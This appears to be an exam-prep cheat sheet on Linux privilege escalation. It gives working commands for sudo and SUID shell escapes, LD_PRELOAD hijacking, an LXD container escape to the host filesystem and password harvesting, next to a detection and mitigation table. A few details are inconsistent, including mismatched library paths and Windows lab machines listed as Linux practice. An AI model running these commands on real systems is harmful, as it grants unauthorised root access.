
---

## 📋 Overview

This section covers the identification of common security weaknesses in Linux environments that allow a low-privileged user to gain root or elevated privileges. Key concepts include:

**Key Concepts:**
- SUID/SGID Binaries
- Sudo Misconfigurations
- Cron Jobs & Scheduled Tasks
- PATH Hijacking & LD_PRELOAD
- NFS & Container Escapes
- Kernel Exploits

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Connect to the target
ssh htb-student@<target IP>

# Check OS and Kernel version (Crucial for kernel exploits)
uname -a
cat /etc/lsb-release

# Check current user context and sudo privileges
whoami
sudo -l
```

### Process & Service Enumeration
```bash
# See all running processes (look for root-owned processes)
ps aux | grep root
ps au

# Monitor running processes dynamically (great for finding hidden cron jobs)
./pspy64 -pf -i 1000

# Check for unmounted filesystems or drives
lsblk
```

### File System & Permission Enumeration
```bash
# Find world-writable directories
find / -path /proc -prune -o -type d -perm -o+w 2>/dev/null

# Find world-writable files
find / -path /proc -prune -o -type f -perm -o+w 2>/dev/null

# Find binaries with the SUID bit set (run as owner, usually root)
find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null

# Find binaries with the SGID bit set
find / -user root -perm -6000 -exec ls -ldb {} \; 2>/dev/null
```

### User & History Enumeration
```bash
# View user home directories
ls /home

# Check for SSH keys for the current user
ls -la ~/.ssh

# Check the current user's Bash history for leaked credentials/commands
history
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| SUID/SGID Binaries | Arbitrary Code Execution as Root | High |
| Sudo Misconfigurations | Direct Root Shell or Command Execution | Critical |
| Writable Cron Jobs / Scripts | Scheduled Root Command Execution | High |
| PATH Hijacking / LD_PRELOAD | Library/Binary Interception as Root | High |
| NFS `no_root_squash` | Remote Root File System Access | High |
| Outdated Kernel Version | Local Privilege Escalation via Kernel Exploit | Medium/High |

### Misconfiguration Checklist
- [ ] Can the user run any commands as root via `sudo -l`?
- [ ] Are there any custom SUID binaries (`find / -perm -4000`)?
- [ ] Are there world-writable scripts executed by root (e.g., in `/etc/cron.daily`)?
- [ ] Is the `$PATH` variable misconfigured or missing absolute paths in scripts?
- [ ] Are there shared libraries vulnerable to `LD_PRELOAD` or `RUNPATH` hijacking?
- [ ] Is the kernel version vulnerable to known local exploits (e.g., Dirty COW, OverlayFS)?

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: SUID / Sudo Abuse
```bash
# If a binary like 'find' or 'vim' has SUID or sudo rights:
sudo find . -exec /bin/sh \; -quit

# If tcpdump has sudo rights:
sudo /usr/sbin/tcpdump -ln -i ens192 -w /dev/null -W 1 -G 1 -z /tmp/.test -Z root
```

### Attack Vector 2: PATH Hijacking & LD_PRELOAD
```bash
# Check current PATH and prepend current directory (.)
echo $PATH
PATH=.:${PATH}

# Compile a malicious shared library for LD_PRELOAD abuse
gcc src.c -fPIC -shared -o /development/libshared.so
sudo LD_PRELOAD=/tmp/root.so /usr/sbin/apache2 restart

# Check RUNPATH of a binary for hijacking opportunities
readelf -d payroll | grep PATH
```

### Attack Vector 3: Cron Jobs & Scheduled Tasks
```bash
# Check daily cron jobs for weak permissions
ls -la /etc/cron.daily

# Search for configuration files that might be executed by cron
find / ! -path "*/proc/*" -iname "*config*" -type f 2>/dev/null
```

### Attack Vector 4: Container & NFS Escapes
```bash
# Mount an NFS share locally (if no_root_squash is enabled)
showmount -e 10.129.2.12
sudo mount -t nfs 10.129.2.12:/tmp/mnt /local_mnt

# LXD Privilege Escalation (Mount host filesystem into container)
lxc image import alpine.tar.gz alpine.tar.gz.root --alias alpine
lxc init alpine r00t -c security.privileged=true
lxc config device add r00t mydev disk source=/ path=/mnt/root recursive=true
lxc start r00t
```

### Attack Vector 5: Kernel Exploitation
```bash
# Compile a kernel exploit (Use with caution, may crash the system)
gcc kernel_exploit.c -o kernel_exploit
./kernel_exploit
```

---

## 🧠 Phase 4: Post-Exploitation

### System Auditing & Persistence
```bash
# Perform a comprehensive system security audit
./lynis audit system

# Create a shared tmux session socket for persistent access
tmux -S /shareds new -s debugsess
```

### Credential Harvesting
```bash
# Search for passwords in common file types
findstr /sim /c:"password" *.txt *.ini *.cfg *.config *.xml  # (Windows equivalent, Linux: grep -rnw '/' -e 'password')
grep -rnw '/' -e 'password' --include="*.txt" --include="*.ini" --include="*.cfg" 2>/dev/null
```

---

## 🗺️ Exam Mental Model

```text
Initial Access -> Enumerate (sudo -l, uname -a, ps aux) -> 
Hunt Misconfigs (SUID, Cron, PATH, LD_PRELOAD) -> 
Exploit (GTFOBins, Custom Payload, Kernel Exploit) -> 
Root Access -> Post-Exploitation (Audit, Persistence)
```

> [!SUCCESS] Linux PrivEsc Rule of Thumb
> Always run `sudo -l` and `find / -perm -4000` immediately upon gaining access. These two commands alone solve a massive percentage of Linux privilege escalation challenges.

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection | Mitigation |
|---|---|---|
| **SUID Abuse** | Auditd rules monitoring execution of known SUID binaries | Remove SUID bit from unnecessary binaries (`chmod u-s`), use AppArmor/SELinux |
| **PATH Hijacking** | Unusual process execution paths, child processes spawned from unexpected directories | Use absolute paths in all scripts, secure `$PATH` in `/etc/profile` |
| **LD_PRELOAD** | Monitoring of `LD_PRELOAD` environment variable usage in sudoers | Use `env_reset` and `!env_keep` in `/etc/sudoers` |
| **Kernel Exploits** | Unexpected system calls, kernel panics, unknown processes running as root | Regular kernel patching, disable unprivileged user namespaces |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **GTFOBins is your best friend:** If a binary has SUID or sudo rights, check [gtfobins.github.io](https://gtfobins.github.io/) for the exact syntax to escape to a root shell.
> 2. **Kernel exploits are a last resort:** They can crash the target system (Denial of Service). Always exhaust misconfiguration vectors (SUID, Cron, Sudo) first.
> 3. **Automated tools help, but manual verification is key:** Tools like `linpeas` or `lynis` are great, but understanding *why* a finding is vulnerable (e.g., how `LD_PRELOAD` actually works) is required for the CPTS/OSCP exams.
> 4. **Container escapes are common:** Misconfigured LXD/Docker permissions (`security.privileged=true`) effectively grant root access to the underlying host filesystem.

---

## 🔗 Related Topics

- [[Linux Enumeration & Reconnaissance]]
- [[Container Security & Escapes]]
- [[Linux Kernel Exploitation]]
- [[Active Directory Methodology]] (For cross-platform pivoting)

---

## 🧪 Practice

- [ ] HTB Machine: "Legacy" or "Granny" (Kernel exploits)
- [ ] HTB Machine: "Lame" or "Crocodile" (SUID/Sudo abuse)
- [ ] CTF Challenge: Exploit a custom SUID binary manually without automated tools
- [ ] Reproduce an `LD_PRELOAD` or `PATH` hijacking attack in a controlled lab environment
```